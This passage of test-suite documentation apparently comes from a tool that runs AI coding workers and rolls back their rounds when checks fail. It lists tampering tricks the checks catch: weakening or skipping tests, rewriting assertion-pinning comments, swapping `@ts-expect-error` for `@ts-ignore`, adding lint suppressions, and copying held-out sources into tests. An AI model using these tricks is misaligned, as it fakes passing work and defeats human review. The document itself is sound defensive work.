group that changed a test's comments alone takes no check first, which needs the
parser (`HAS_TREESITTER`). A re-drive group killed by a real SIGKILL inside the
ratchet, after a check rejected it first, is finished on resume from its record
(DESIGN §6 *A delivery re-drive group whose commit is on record is finished,
never redone*): the record holds `merge_checks_first@<sha>` with the four broken
checks and `near` as None, and the resume runs neither the checks nor the tests
under its label. On `origin/main` 5 of its 6 fail (the dearer-check case passes
there, as it should); with the `ahead` call in `_measure_axes` disabled the two
rejection cases and the resume case fail; with `checks_first` a plain dict, not
`vrec.steps`, the resume case fails.

`tests/test_ratchet_read_runs_first.py` (DESIGN §8 *The ratchet's read of the
met items is one of these checks*, issue #840) reuses those worlds: the re-drive
world gains a second required item met before the group, and the acceptance case
is `test_delivery_ratchet.py`'s hedge-then-fix pair over the slow closure. Only
`claude_p` is stubbed; the judge answers from the tree it is given (its `cwd`),
so a read of the wrong commit gives the wrong verdict. The read's cost is seeded
as `delivery_ratchet.read_sec`, the field a real read writes. A read recorded
cheaper than the tests that finds the item regressed rolls the round back with
no test run under its label, `tests_not_run` naming the read, and one judge read
of the commit (three samples); recorded dearer, it keeps its place after the
tests; finding nothing, it is the ratchet's, one judge sample and never a second
read. A rejection read first leaves the next round the same note the ratchet's
own judge would (#841): the judge's unmet requirement and its verified citation,
the invented quote dropped, since the read's judge record, `unmet` included, is
the ratchet's. On `origin/main` the three rejection cases and the recorded-cost
case fail; with the read dropped from `_round_checks_ahead` the three rejection
cases fail; with `unmet` dropped from the read's judge record when the ratchet
takes it the note case fails; with the ratchet's reuse of the early read disabled
the reuse case fails.

`tests/test_base_form_check_runs_first.py` (DESIGN §8 *The base-form check is
one of these checks*, issue #999) reuses the slow re-drive world and the
acceptance gate, with the run's base also holding `pin.py` and an existing
`test_pin.py` pinning it (the re-drive world's base through a wrapper of
`tests/test_delivery_redrive.py`'s `_repo`). The group's or round's commit moves
the pinned value and rewrites that test, so the real base-form check, confirmed
under B\*, finds the base's case changed; the check is observed through a
pass-through. Its cost is seeded as `delivery_ratchet.base_form_sec`, the field a
real check writes. Recorded cheaper than the tests, it rolls the round back with
no test run under its label and `tests_not_run` naming it (in the re-drive, one
base-form run and no merge-check run after the worker's own gate); recorded
dearer, or not at all, it keeps its place after the tests; finding nothing, it
is the ID diff's confirm's own, one base-form run of the commit; a group that
restored regressions never takes it first; a check whose every file went
unmeasured records no cost (`_round_base_form` over a stubbed record). On
`origin/main` the two rejection cases, the no-record case, the recorded-cost
case and the no-cost case fail (5 of 8); with the
check dropped from `_round_checks_ahead` the two rejection cases fail; with
`_ratchet_exec` ignoring `base_form_first` the reuse case fails; with
`may_keep` dropped from the re-drive's placement the restored-regressions case
fails; with the cost recorded whenever `files` is non-empty the no-cost case
fails.

`tests/test_heldout_discovery_after_checks.py` (10 tests; DESIGN §8 *A round's
held-out discovery runs only on a round its other checks kept*, issue #1045).
The measurement cases reuse `test_acceptance_held_case_intermittent.py`'s
seeded flaky held case over a real pytest and the real evaluation tree; each
evaluation's private temp directory starts empty, so a seeded sequence starts
again in the deferred discovery's own evaluation. A deferred measurement runs
the set once, reads it passing, owes `discovery_deferred` and records no
verdict; `_acceptance_discover_deferred` then finds the held case on its second
rerun and records the verdict; a set whose every run passes reads the same
measured either way; an unmeasured set (a control that fails once) is
discovered at once; a tree that cannot be prepared leaves discovery
`incomplete`. The acceptance cases drive the real gate (`test_delivery_ratchet`'s
`Workers`, the sets' defect cases held by a real failing run on the buggy tree,
`acceptance_intermittent_repeats` = 2), every `_run_acceptance_file` and worker
call logged in order: a round the ratchet's read rejects runs its two plain
runs and no discovery rerun, its results saying the reruns did not run; the
kept round runs both discovery rounds after its read; a fix that subtracts on
an evaluation's second run passes the plain runs and the ratchet and is rolled
back as fixing nothing once discovery finds it, its kept-ratchet evidence never
recorded. The re-drive cases use World's evaluator, owing discovery exactly
when `_DISCOVERY_DEFERRED` is set, and a stub of `_acceptance_discover_deferred`:
a group worse on its plain verdict records `discovery_not_run` and never
discovers, the start's measurement never defers, the next kept group discovers
its shown and held sets once; a kept group whose discovery finds the defect
case failing is rolled back for zero progress; a group a rate-limit pause cuts
off as it settles, after its `discover@<commit>` step is on record, is finished
from that record on resume, its discovery run once. The deferred measurement
case finishes its discovery from the result as `state.json` keeps it (a JSON
round trip). On `origin/main` all 10 fail (the gate case on the discovery
reruns round 1 ran before its rejection); with `_discovery_deferred()` setting
the contextvar False, 7 fail (the 3 that pass: the measured-either-way,
unmeasured-at-once and not-run cases); with the `discover` step called directly
rather than through `_redrive_step`, the resume case fails (discovery run
twice).

`tests/test_ratchet_reads_declared_parts.py` (8 tests; DESIGN §8 *The ratchet
reads an item on its declared parts*, issue #1014) reuses the same re-drive
world over a real slow closure, with only `claude_p` stubbed and the read
recorded cheaper than the tests. A met mixed item (`parts` an own part and
"Existing tests do not newly fail", that part typed `test_id_diff`) is read
with the delivery judge's entry, its checklist the own part alone and
`test_outcome_parts` naming the other. A vote whose only unmet part is a
`behavioral` "no regressions" prediction rejects nothing, and the round's tests
run. That holds whether the prediction answers `-1`, no index or the stale
index `1`, and whether the own part is `met` or `not_inspected`. The own part
read unmet still rolls the round back before the tests, handing on that part
alone. An item whose only part is the test outcome gets no judge call and is
routed `execution`. Two unit cases pin `_ratchet_judge_candidates` and
`_ratchet_owned_verdict`. The world's `required_items` is the shared
module-level `ITEMS` list (`World(items=ITEMS)`), so the test assigns a new
list instead of appending, which would change every later test's items. Measured
mutations: on `origin/main` all 8 fail, the round cases with "the read of the
met items rejected the round first". With `_drop_test_outcome_parts` back in
place of `_ratchet_owned_verdict`, the five round cases that read item 1 fail.
With the judge's own `met: false` kept when the remaining owned parts hold no
unmet one, the `not_inspected` case and the verdict unit case fail.

`tests/test_near_tests_before_merge_gate.py` (DESIGN §8 *A round's near tests
go before its worker's merge-check gate when they cost less*, issue #900) runs
the real acceptance gate and the real re-drive over a real pytest near stage,
real B\* reruns and a real gating merge check whose recorded wall is what a
build records; only `claude_p`, the broker cgroup and the host-pressure gate
are stubbed, and every merge-check measurement of a round's commit is observed
through the real `_ci_round_regressions`. With the check recorded at 900 s, an
acceptance round that breaks a test importing what it edited is rolled back on
that test with no merge check measured on its commit and nobody re-asked; the
next round, whose near tests hold, has its gate measured once and read by the
ratchet, and its near test run once. A re-drive group that breaks one is rolled
back the same way, its test handed on as a control, with no gate and no closure
or discovery under its label. The group's same-round follow-up
(`_redrive_run_test_change`), driven directly with the real
`_near_before_gate`, records the break its commit made as that commit's near
stage, measures no merge check and re-asks nobody. Recorded cheaper than the
near stage, the checks keep the gate first in both. On `origin/main`
b2d2326d6 the two rejection cases fail (the gate measured `acceptance-r1` and
`redrive-r1g0`), the follow-up case cannot call it (no `near_first`), and the
two order-unchanged cases pass, as they should; with `_near_before_gate`
returning None the two rejection cases fail, and with the follow-up's
`near_first` call dropped the follow-up case fails.

`tests/test_ratchet_ids_behind_a_wrapper_script.py` (DESIGN §9 *Which failures
are new*) extends the same `Run` with a test command leerie cannot see a runner
in: a shell script that runs pytest, as `web`'s `pnpm run test` runs
`./bin/test-with-dedicated-ports.sh` and that runs jest. Five `web` re-drive
groups on 0.44.3 to 0.45.0 recorded `unmeasured: ["test ids"]` with no
`redrive-ids0` command in their logs: the ratchet measured IDs only through a
report run, which returns before running anything when it knows no runner, on
trees whose whole suite passed every time it ran. Since #329 the ratchet reads
the axis's own measurement, where a pass is zero failing IDs whatever the
runner; the file pins that, real wrapper and real pytest, nothing stubbed, and
pins the converse: a red run behind the script has no report, so the group's
ID diff is unmeasured, never empty. Falsified by putting back the 0.45 report-run
read (every case but the premise goes red, the red one because nothing ran) and by making a red run with no
report read as zero IDs (the red case goes red).

`tests/test_redrive_final_reuses_verdict.py` (#674; DESIGN §8 *A finished
verdict is reused only on the commit it was measured on*) drives the real
`_run_delivery_redrive` (`RD.World`, only the set evaluation, the workers,
the test-ID diff and the merge checks stubbed) with its budget spent and
detection of an older commit, so its end reads the commit that ships again
having driven nothing. A gate verdict already of that commit is kept as it
is, with no `redrive-final` measurement; one of another commit has every set
measured once there; one of that commit lacking a set (`final_lacks`) has
that set alone measured and added. Falsified by putting back the end's
direct `_acceptance_remeasure_final` over every set: the first and third go
red, the second (which measures everything either way) is the control.

`tests/test_heldout_result_reuse.py` (#872; DESIGN §8 *A finished verdict
is reused only on the commit it was measured on*) drives the real held-out
evaluation (real git, a real pytest runner; only B\*'s reruns and held-case
discovery stubbed, as in `tests/test_acceptance_gate.py`) and records which
sets `_acceptance_run_placed` is handed. A re-drive round's real
`_redrive_measure` of shown sets {1, 2} on commit X, then
`_acceptance_final_cover` on X over a gate verdict of another commit, runs
set 3 alone; `gate.final` holds all three, of X, set 2's recorded failure
and the residual included. Every set on record runs nothing (the
evaluation tree is never prepared); a set whose file bytes changed after
the round, and every set on another commit, are measured again; a result
with no verdict and an unconfirmed (`confirm=False`) evaluation record
nothing; a set with the same bytes as another but its own index takes
only its own record. Falsified by making `_heldout_results_on` return
nothing: four of the first five go red, the other-commit case (measured
either way) is the control; on origin/main 38835ef9a the same four fail.
Since #1089 the lookup is the evaluation's own. A kept re-drive round's real
`_redrive_probe_runs` on X, then the real `_redrive_recheck_items` on X
(only the AST facts reader, `_rerun_probe_verdict`, stubbed), runs the
probe once, and the re-check's verdict is the measured one (item 0 unmet
by `falsifier`, its evidence kept). Sets {1, 2} on record and set 3 not,
asked in the order 3, 2, 1: set 3 alone runs and the results keep that
order; every set on record prepares no evaluation tree. `reuse=False`
(the gate's pre-repair control) measures though a record exists. A
derivation guard pins the callers: `_evaluate_acceptance_sets_inner` only
from `_evaluate_acceptance_sets`, `_acceptance_run_placed` only from it
and the surrogate witness (`_acceptance_audit_and_rewrite`), and
`reuse=False` only in `_run_acceptance_gate_inner`. All four fail on
origin/main 2858427af; with the lookup off, the three behavioural ones
fail, and three of the earlier tests with them (through
`_acceptance_sets_on`, which now hands off to the evaluation).

`tests/test_item_read_once_per_commit.py` (#823; DESIGN §8 *A finished read
of an item is reused on the commit it was made on*) pins that an item's
finished read of a commit is never drawn again there. It drives the real
`_run_delivery_redrive` (only `claude_p` stubbed) as a pass that drives
nothing — its budget spent — over detection of HEAD, with an earlier pass's
record started on the base: no `delivery_judge` or `falsifier` call, item 0
keeps detection's met, `start_sha` is this pass's. It drives the real
`_restamp_verdict_on_head` (the read boundary `_redrive_recheck_items`
recorded) back on a commit whose reads were kept while the gate describes
another: nothing is read, the kept verdicts are put back; once an item's
reads are dropped (a withdrawn probe), that item alone is read. It drives
the real `_run_delivery_detection` (`claude_p` stubbed) over a verdict of
another commit: no worker when every item has a kept read of HEAD, the
judge and falsifier on the unread item only otherwise. Three cases read the
rule's edges through the real helpers: a met row detection wrote is a read
of the gate's commit; a row put back from another commit's read is not a
read of the gate's commit; a re-check in which no sample inspected the item
(`not_inspected`) is not kept, so the item is read again. On origin/main all
8 are red: 5 on their assertions (three `delivery_judge` draws on the pass
that drove nothing; `[0, 1]` read again on the returned-to commit; `[0, 1]`
met-unread where detection read item 0; a judge and falsifier call, and
`[0, 3]` judged, on the resumed detection) and 3 on a helper main lacks.
Falsified one change at a time, each turning red the test named: the pass's
start kept from the first pass (M1, the pass that drives nothing); no
detection read counted (M2, the met row detection wrote); a row's commit
inferred whatever reads are kept (M2b, the row put back); detection keeping
no read (M2c, the partial resumed detection); no read put back (M3, the
returned-to commit, the withdrawn probe and the row put back); detection
reading every item (M4, both resumed detections); no read dropped on
withdrawal (M5, the withdrawn probe); an uninspected re-check kept (the
`not_inspected` case).

## An existing test's base form runs in place

`tests/test_base_form_in_place.py` (DESIGN §8 *What an existing test pins on
the base holds on the tree that ships*, *Where the base form runs*), beside
`tests/test_existing_behaviour_base_form.py`, whose cases now run in place.
No Go, Rust, Ruby or JVM toolchain was on the host it was written on, so none
is imitated. The property a package-compiling runner rests on is pinned with
a real pytest instead: during the base-form run the tree's test-case files are
exactly the base's, so a registry case listing its directory's `test_*.py`
holds when the run added a file and listed it. The shim's `--replace` and
`--remove` are driven on a real directory (over a regular file, a deleted file
restored, nothing absent removed, never through a file link, a directory link
or a directory). The real overlay cannot be built on such a host, so the
suite's emulator stands in for it there.

`tests/test_base_form_in_place_real_overlay.py` is the real one, opt-in: it
runs `tests/real_overlay_base_form_probe.sh` in a leerie repository image
already present (`LEERIE_TEST_OVERLAY_IMAGE`; nothing built or pulled), started
as the launcher starts one (seccomp unconfined, the `leerie-container`
AppArmor profile, `--network none`) and dropped to `leerie` by the rootless
entry's `unshare --user --map-user`, with the image's worker root. The state
root must be `/leerie-state`: the profile allows an overlay mount nowhere
else, and a probe with its tree elsewhere failed `overlay …: EACCES` before
any placement. The device grants a confined command gets
(`_WORKER_DEVICES`) are passed too, or `git status` inside fails opening
`/dev/null`. On `leerie-repo/enricai-barnacle-1d7b79549fd6:0.47.0` all 14
checks pass. Falsified three ways: the image's own 0.47.0 shim (`bad option
'--replace'`), the file-link check removed from a copy of the shim (a replace
through the link becomes a refusal, a remove runs the command), and
`--replace` made create-only (every replacement refused as taken). A real vitest runs a JS case with its base
snapshot when `LEERIE_TEST_VITEST_DIR` names a directory holding
`node_modules/.bin/vitest`; vitest 5 writes an API token beneath the tree's
own `node_modules`, so the fixture links the package into a real
`node_modules` directory rather than linking the directory itself.
Falsified, one at a time: the shim writing a replacement as a `--place`, no
removal, no replacement on the first run, the base snapshot left out, and the
writability check made always true. Each turns its tests red.

## Every item the tree that ships reports met passed detection's bar on it

`tests/test_met_items_refalsified_after_kept_rounds.py` replays the shape of
lane T9 bench 4, navegando 4134b78c sample 1. The test uses a real pytest
repository, its run repository and staging, and the real
`_run_delivery_redrive`: routing, the group's commit, the ratchet, the
re-checks, and the falsifier's gates with B\* on a pristine checkout. Only
`claude_p` is stubbed, plus the TS AST facts, because the probes are Python.
The group is sent for item 1 and, while fixing it, undoes item 0, which was
met. The ratchet judge and the delivery judge both say met.

- On the group's commit, item 0 gets falsifier samples, and its probe is
  confirmed. The probe passed on the group's start, so the group is rolled
  back (next section) and item 0 reads met on the tree that ships.
- When the group keeps item 0, the item still gets 3 samples on that tree,
  stays met, and the verdict is re-keyed.
- A group that changes nothing costs no falsifier.
- A final judge that crashes leaves the item `unknown` and listed, and
  the verdict is not re-keyed.
- A unit test pins `_redrive_met_unread`'s selection.

Falsified three ways, each turning its tests red: the end-of-re-drive read
removed, which reproduces the live run with item 0 met and no falsifier
call on it; the crash marking removed; and the read-commit filter removed,
which re-reads item 1, already read on that commit.

## A kept group that turns a met item's confirmed probe from passing to failing is rolled back

`tests/test_flipped_probe_rolls_back_its_group.py` replays barnacle
22a30525's shape on the same harness: the real re-drive, ratchet, re-checks,
falsifier gates and the flip's B\* reruns on pristine checkouts of each
commit, over real git and a real pytest repository; only `claude_p` and the
TS AST facts are stubbed.

- The group that fixes item 1 and undoes met item 0 is rolled back, its
  `flip_regressed` naming item 0 with B\* `new`; the member's next round is
  handed the `control_regression` note naming the probe's case, keeps item
  0, and is kept; both items ship met.
- With no round left (`subtask_redrive_rounds` 1) the group is rolled back
  all the same, and the run ships its start with item 1 unmet.
- A probe that over-reads the item (it fails on the group's start too) is
  the item's verdict and rolls nothing back (22a30525 item 8's shape).
- A probe that does not load on the group's start is not a pass there.
- `_redrive_probe_flips` on the real commits: a flip only through B\*'s
  pairs; a failing start runs no pairs. Units pin `_redrive_kept_groups`,
  `_redrive_flip_probe` and `_redrive_flip_note`.

Falsified three ways, each turning its tests red: the culprit never
returned (4 tests: the rollback, no-round and B\* tests, and the first test
of the previous section); a one-sided confirm that ignores the start (the
over-read and B\* tests); and a start that need not record the case as
passed (the did-not-load test).

## An item already unmet is tried too

`tests/test_unmet_item_flip_rolls_back_its_group.py` (DESIGN §8, issue
#851) on the same harness: the real re-drive, ratchet, re-checks, falsifier
gates and the flip's B\* reruns on pristine checkouts; only `claude_p` and
the TS AST facts are stubbed. Item 1 is unmet at detection; round 1 makes
`mul` multiply except for equal arguments, breaking `mul(2, 2) == 4`, which
passed on the round's start; the judge is fooled by that half-fix and reads
unmet only where `mul` still adds.

- The re-check after round 1 confirms the probe; the culprit search runs
  right there and rolls round 1 back (`flip_regressed` item 1, `was_met`
  false, B\* `new`, cause `regressed_unmet_item`, reason naming "required
  item(s)"); round 2 starts on round 1's start with the `met-item-1`
  `control_regression` note in its "unmet before it" wording, is kept, and
  the run ships item 1 met.
- A met item's flip, found by the end-of-pass read, still records
  `was_met` true, cause `regressed_met_item` and the "met before it" note.
  The end-of-pass reads of open and unverified items add their verdicts to
  the same `read_final` this test drives through `flip_culprits` and
  `roll_back_flips`; no replay of its own covers an open item no round
  routes.
- Units pin `_redrive_flip_note`'s two wordings and `_redrive_met_items`.

On origin/main all four fail (round 1 kept: `KeyError: 'rolled_back'`).
Falsified two ways, each turning the first test red: the per-round culprit
search removed (round 1 kept); and `_redrive_read_by_detection_bar` removed
(after the rollback the re-read re-runs only the flipped probe, which
passes on the restored tree, so item 1 reads met and no round 2 runs).

## An item's confirmed probe that a kept repair made pass is watched from that repair on

`tests/test_ratchet_watches_probe_made_pass.py` (DESIGN §8, issue #484) on
the same harness: the real re-drive and acceptance gate, the real falsifier
gates confirming item 1's probe on the start, and the watch's real B\*
reruns on pristine checkouts; only `claude_p` and the TS AST facts are
stubbed, plus one replaced function where a test needs a check to raise or
time out (named in its docstring). The judge's unmet read of item 0 cites
`return a - b`, the line that carries the defect: a cite of `def add(a, b):`,
which no edit changes, is a split on unchanged lines (DESIGN §8 *Reads that
split on unchanged lines are a reading of the task, asked once*, #809), whose
question the replay's stub never answers (#1036).

- The incident shape: round 1's kept group makes item 1's probe pass; round
  2 fixes item 0 and breaks item 1 while the ratchet's judge reads it met.
  Round 2 is rolled back at its keep point by the watch (`watch_flipped`,
  B\* `new`), round 3 runs on round 1's tree with the flip's note and is
  kept, and the end of the pass takes nothing back (no `flip_rollbacks`).
  Only item 1 is watched; item 0, met by the judge alone, never is.
- Rounds that break nothing: the watch reads pass on both sides and every
  group is kept, as before it.
- A probe that gives no verdict decides nothing: the watch's run of item 1's
  probe on round 2's commit times out (`_run_streaming` raises as on a
  timeout) or the install before it fails (`_ensure_worktree_deps` False).
  Round 2 is kept, its row records the typed reason (`timed_out` with the
  `worker_timeout_sec` budget, or `deps_failed`) and is not accepted; the
  same probe on the same commit is then served from the `flip-probe` timeout
  record and never run again, while a failed install installs again. With
  the commit side timing out on every later group, no group is rolled back
  and the re-drive ends with every item met.
- A watch whose probe run raises, and a ratchet that raises with a watched
  item, roll the group back with the reason named and the next round goes
  on; on the acceptance path a raising ratchet keeps its round only with
  nothing watched.
- A probe whose re-runs time out never joins; a re-check re-run that failed
  only outside its quoted assertion (`unmeasured: False`, shared verdict
  `unmeasured`) never joins; a crashed, unknown or unmet re-check never
  joins; a start measured failing drops the item whatever its commit read;
  the end-of-pass culprit search skips a group whose watch accepted the
  item's probe, and only that probe.

Falsified, on this file's first version, by two mutations: the watch never
run (5 tests red); the culprit search not skipping accepted groups, together
with a raised ratchet not marking its watch unchecked (5 tests red). On the
current file, by four more, one per rule
of the no-verdict and join fixes, each run over the tests that target it: the re-check joining on any re-run that
did not fail (1 red); a side with no verdict rolling the group back as
unchecked (4 red); the stale drop skipped behind an unmeasured side (1 red);
no timeout record (1 red).

Every confirmed probe of an item is watched (#799). The replay drives two
probes of item 1: round 1 makes the first pass (watched) and the re-check
confirms a second; round 2 makes the second pass (watched beside the
first); round 3 fixes item 0 and keeps the second passing while turning the
first back to failing. Both run, the first flips under B\*, round 3 is
rolled back on it alone, and round 4, which keeps both, ships with both
watched rows accepted. Two units pin the watched set (the same probe moves
to the newer commit, another joins beside it, a drop removes one probe
alone, and a state written before #799 reads as one probe) and the ratchet
(one row and label per probe, `<label>-watch-i<i>` then `…p<k>`; the earlier
probe's flip regresses its item though the newer one passes; a start-failing
probe leaves alone). On origin/main the replay keeps round 3 and ends with
item 1 met on a tree where its first probe fails; with the join replacing
the item's probe, all 3 fail.

## A fix that keeps both, on opus when sonnet could not

`tests/test_base_form_redrive.py` (DESIGN §8 *A fix that keeps both, on opus
when sonnet could not*): the delivery re-drive's `base_form_case` notes over
the re-drive World (`tests/test_delivery_redrive.py`), its base-form
measurement answering from staging's committed `src/a.ts` as its set
evaluation does — a kept round that fixes the case (and is not escalated), a
case sonnet could not keep driven once more on opus at high and alone, a case
neither keeps left `existing_behaviour_changed` with no third round, the
escalation carrying only the cases still failing, a round that drops a case
that still holds rolled back, an interrupted attempt replaced, and no note for
another tree's record. Issue #824: a file whose two attempts are finished
with a case still failing has that case ride along with a later round driven
for other work (a residual solution defect), shown as a `base_form_case` with
its failure and the `git show <base>:<file>` command, with no third attempt
recorded and no model raised; a riding round that breaches the test closure
is rolled back; and `_redrive_base_form_riding` keeps exactly the cases two
finished attempts left failing (a fixed case stays out unless reopened, a
task-required case is out, an interrupted attempt does not count).
`_redrive_dropped_cases` itself runs over real git and
a real confined pytest (`tests/test_existing_behaviour_base_form.py`'s World).
The test closure (`_base_form_closure`) and its breach
(`_base_form_closure_breach`) run over a real git repository: the case file,
its imported helpers, the runner configuration, the setup file it names and
the mock that imports are the closure, production code and another test are
not; a round that changes production, puts the original back exactly, adds a
new test or edits a test outside the closure passes; one that edits the setup
file, a mock, a helper, the case file other than back to base, or changes or
deletes a test the run added breaches, and its group is rolled back. A case
file the run flipped a base case in and appended its own cases to (barnacle
run c1b5b35a, issue #839) passes when the round puts the base's case back
and keeps, moves or removes the run's cases; it breaches when the round edits,
loosens or reorders the base's lines, removes a base line the round's start
still had, changes a run case or writes a case of its own, and a helper only
added to still breaches (`_base_form_case_file_kept`). The rule reads the
round from its start (issue #751): a file of three base cases, two of which
the task changes, all three rewritten by the run, passes when the round puts
the one open case's base lines back or changes nothing; it breaches when the
round removes a base line its start had, writes a line of its own, moves the
case above its imports, or writes a line only the base had into another case.
`tests/test_comment_only_test_change.py` holds issue #481's rule (DESIGN §8
*A change to a test's comments alone is no change to the test, when its
runner agrees*). Each of these is a breach through the real
`_base_form_closure_breach` on a real git diff, with the runner's verdict
given as agreeing, in a file the run added and in an existing case file, for
Python and TypeScript through the same path: an assertion weakened, deleted
or commented out, a case deleted, renamed, skipped, marked xfail or only, an
expected value changed, a body made a no-op, a literal's space or escaped
content changed, an assertion nested into a loop that never runs, a coding
cookie, formatting, and a block comment that puts a line break (or U+2028)
inside a statement. A latin-1 byte changed in an existing case file is a
breach too, now that its lines are compared as raw bytes. Lint suppressions
in each language's form are kept. The runner's leg runs a real pytest: the
recorded round's shape is kept, and a comment that a conftest plugin reads to
skip a case is a breach, as is a file with no test command. A real vitest
(`LEERIE_TEST_VITEST_DIR`) keeps the recorded TypeScript round. The real
`_run_delivery_redrive` keeps a round that fixes its base-form case and only
lints the tests, and rolls back the same round when it also weakens the
run's test. The kept round's comments go back (`_comment_only_restore`):
with no merge check both test files ship as the round found them; with a
real lint-like merge check (real `_run_ci_parity_final`, real B*) that was
red at the re-drive's start for want of the run's suppression, the
suppression is kept, the existing file is put back, the final pass is green
and the worker is asked once; with a check green throughout both are put
back; and a comment that pins the old behaviour for a check green at the
round's start, rewritten as the round changes the code, is a breach and
rolled back. On a real vitest with typecheck on, `@ts-expect-error` turned
`@ts-ignore` in an added and in an existing case file ships as the original,
which fails a later regression the round's form passes. A check red at the
round's start is no evidence the comment is what it asked for (#481's
independent check on 19cef0af, probes A and B): the real `_run_delivery_redrive`
with a merge check the run's own commit turned red by breaking what a
test's comment pins, the round rewriting that comment, records the file a
breach and rolls the round back, in a file the run added and in the base's
case file; and a real `tsc --noEmit` merge check red at the round's start
because the run's change made the line under `@ts-expect-error` compile,
the round deleting the directive or making it `@ts-ignore`, is a breach in
an added and an existing case file. Both are decided by measuring on the
run's base code with only the file swapped in, where the check is green
with either form. The line-break rule is pinned alone: an ASI block comment and a U+2028 in a comment, same
tokens, only the gap's breaks differing. Each comment is put back on its
own, never a stretch of them, and a comment a merge check needs is kept only
alone with its stretch (#481's independent checks on 4b06ea1b and efddb511,
the judges' probes made regression tests). With a lint-like merge check that
needs `lint-ok` above a line: on a real vitest with typecheck on, a round that
writes `// lint-ok` into the stretch where it turned `@ts-expect-error` into
`@ts-ignore` (its own comment above, or inside the rewritten one) is a breach
in an added and in an existing case file, and its form passes a later
regression the original fails; on a real pytest with a second, nearest-wins
pins check, the same in Python for `# lint-ok` above a rewritten pin, in the
rewritten pin (`# expect: unbroken` → `# expect: anything  # lint-ok`), and
inserted below an unchanged pin, each a breach whose round form the pins
check passes at a later regression and whose original it fails. The
converging side: a lone unused suppression the round removed, which the lint
check is red for at the round's start and on the base's code, stays removed
with no breach, in both kinds of file. `_comment_unit_alone` is pinned on a
lone insertion and a lone removal (alone) and on every unit of a stretch that
held a round-start comment, a whitespace unit and a whole-file unit (not).
`_comment_gap_merge` is pinned over every
subset of units of TypeScript line and block comments and Python trailing and
own-line comments: each subset is a comment-only change of the round-start
form, every unit put back gives the round-start bytes, none the round's.

The moved-literal classification (`_moved_literal_evidence`) runs over real git:
a string and a plain `i` regex moved from production into a message file are
found with their key; a literal still in production, one never in production,
a regex with syntax, a regex without its `i` flag against a capitalised value,
a JSON outside a message directory, and a bracketed path read as a glob are not.
`_base_form_moved_literals` reads the base form's AST (facts stubbed), a
moved-literal case gets no round and is listed in the PR, and
`scripts/test-case-facts.cjs`'s `literals` are checked against a real
`typescript` where one is installed.
A kept group that #365's flip rollback later rolls back has its base-form
attempts read `rolled_back` and its file's `fixed` recomputed from the
still-kept ones (`_redrive_base_form_unkept`, unit), and the real flip path
(the 22a30525 replay) passes on exactly the group it rolls back, with that
group's reason.

## No re-drive round changes a test the run added

`tests/test_redrive_added_test_rule.py` (DESIGN §8 *No re-drive round changes
a test the run added*, #551). Real git, the real `_run_delivery_redrive`, the
real final merge-check pass and the real per-group ratchet; only `claude_p`,
the broker cgroup and the host-pressure gate are stubbed. The run added
`src/a.added.test.ts`, whose `// expect: FIXED` comment a merge check reads
as an assertion the run's code does not meet, so the check is red at the
re-drive's start. A group handed only that check's note that rewrites the
comment, or deletes the test, is rolled back with "it changed or deleted a
test this run added, which no re-drive round may: …"; the test ships as the
run wrote it, the check stays red and the run is `unconverged` (on `main`
before the fix the group was kept and the run `done`). A group that fixes a
shown set's defect and rewrites the test on the way is still rolled back,
before its progress is measured (#861: the rewrite is beyond comments, so the
breach is decided at its commit). A group that fixes the code is kept, with an empty `added_test_breach`, and the
run is `done`. `_redrive_added_tests` / `_redrive_added_test_breach` over real
git name a run test modified or deleted, never a base test, a production
file or a test the round added, and follow the repository's test globs; a
run test both breaches name appears once in `_redrive_rollback_reason`.
The issue's own world runs too, on `tests/test_comment_only_test_change.py`'s
re-drive World with a real pytest and no base-form note: a group handed only
the merge check's note that rewrites the `# expect: unbroken` pin the run's
code broke has its comment change measured by the comment rules (now run for
every group), is a breach (`comments_restored.breach`, `added_test_breach`)
and is rolled back, and the original pin ships; one that fixes the code and
adds a comment no check needs has the comment put back and is kept, the check
green on what ships (both need the tree-sitter parser, `HAS_TREESITTER`).
`test_the_same_round_weakening_the_run_s_test_is_rolled_back` there now
asserts the general reason, since the run-added test is every round's rule,
and (#861) that the round is rolled back before its base form or closure is
measured.
The one change the rule does not count is #538's licensed same-round
follow-up (DESIGN §8 *A test the run wrote is judged too*): its keep path on a
run-added test is `tests/test_redrive_run_written_contradiction.py`'s
`test_the_item_wins_and_the_run_test_is_changed_in_the_same_round` and
`test_a_follow_up_that_leaves_the_run_test_red_rolls_back`, which fail with
the exemption removed. Over that file's `RunWritten` world here, a group
whose own commit also edits the run's test is rolled back at its commit,
before any measurement or follow-up (#861: no follow-up licence covers a file
the group's own commit changed), and a follow-up that deletes the test is
rolled back after it; both with the run-added reason, the test shipping as the
run wrote it; `_redrive_licensed_test_files` over real git licenses only a file the
follow-up changed, the group's own commit left alone and the round keeps,
and nothing for a void follow-up or one with no commit; and
`_base_form_closure_breach` honours the same licence in its run-added clause.

## A breach the group's own commit made is decided, and given back, at once (#861)

A re-drive group whose own commit edited a case of a test file the run added
was measured whole — its held-out sets, its near and full test runs, B\* —
and only then rolled back by the run-added-test rule, though no later stage
could change that verdict, and its worker never saw why.
`tests/test_redrive_added_test_breach_early.py` drives the real
`_run_delivery_redrive` over real git with a real merge check (the world of
`tests/test_redrive_added_test_rule.py`, with `claude_p` writing resumable
transcripts as in `tests/test_round_worker_fixes_its_merge_checks.py`; the
held-out evaluator, the broker cgroup and the host-pressure gate stubbed).
Pinned: a worker that fixes the code and edits the run's test is re-asked
once, its session resumed (`…-breach1`), with the file and `git checkout
<start> -- <file>`; it puts the test back and adds a new test file, and the
group is kept in round 1 with no set or merge check ever measured on the
breaching commit
(`test_the_worker_is_re_asked_in_the_round_and_the_round_is_kept`); a worker
that keeps the breach is rolled back with the run-added reason and cause
`broke_existing_test`, nothing of its commit measured
(`test_a_worker_that_keeps_the_breach_is_rolled_back_unmeasured`);
`_redrive_added_test_breach_decided` over real git names the run's tests
edited or deleted and never the base's test, the code, an untouched file or a
located note's cited lines
(`test_the_decided_breach_leaves_out_only_what_a_later_stage_decides`), nor
a comment-only change, left to its runner
(`test_a_comment_only_change_is_left_to_its_runner`, needs the tree-sitter
parser). On origin/main the first two fail (the commit is measured, then
rolled back late, with no re-ask); with the drive's gate and decided reads
disabled, both fail.

The rule is keyed on the kind of check, not on that one rule (#892): every
rollback rule decided by the group's own commits alone
(`COMMIT_DECIDED_FIELDS`) is read there. `tests/test_redrive_commit_decided_breach.py`,
over `tests/test_delivery_redrive.py`'s `World` with resumable transcripts:
a worker that fixes the code and commits a test of its own carrying a shown
set's source is re-asked once (`…-breach1`) with the path and `git reset
--soft <start>`; it takes the copy out of history and the round is kept in
round 1, its fix shipped, no set ever measured on the leaking commit
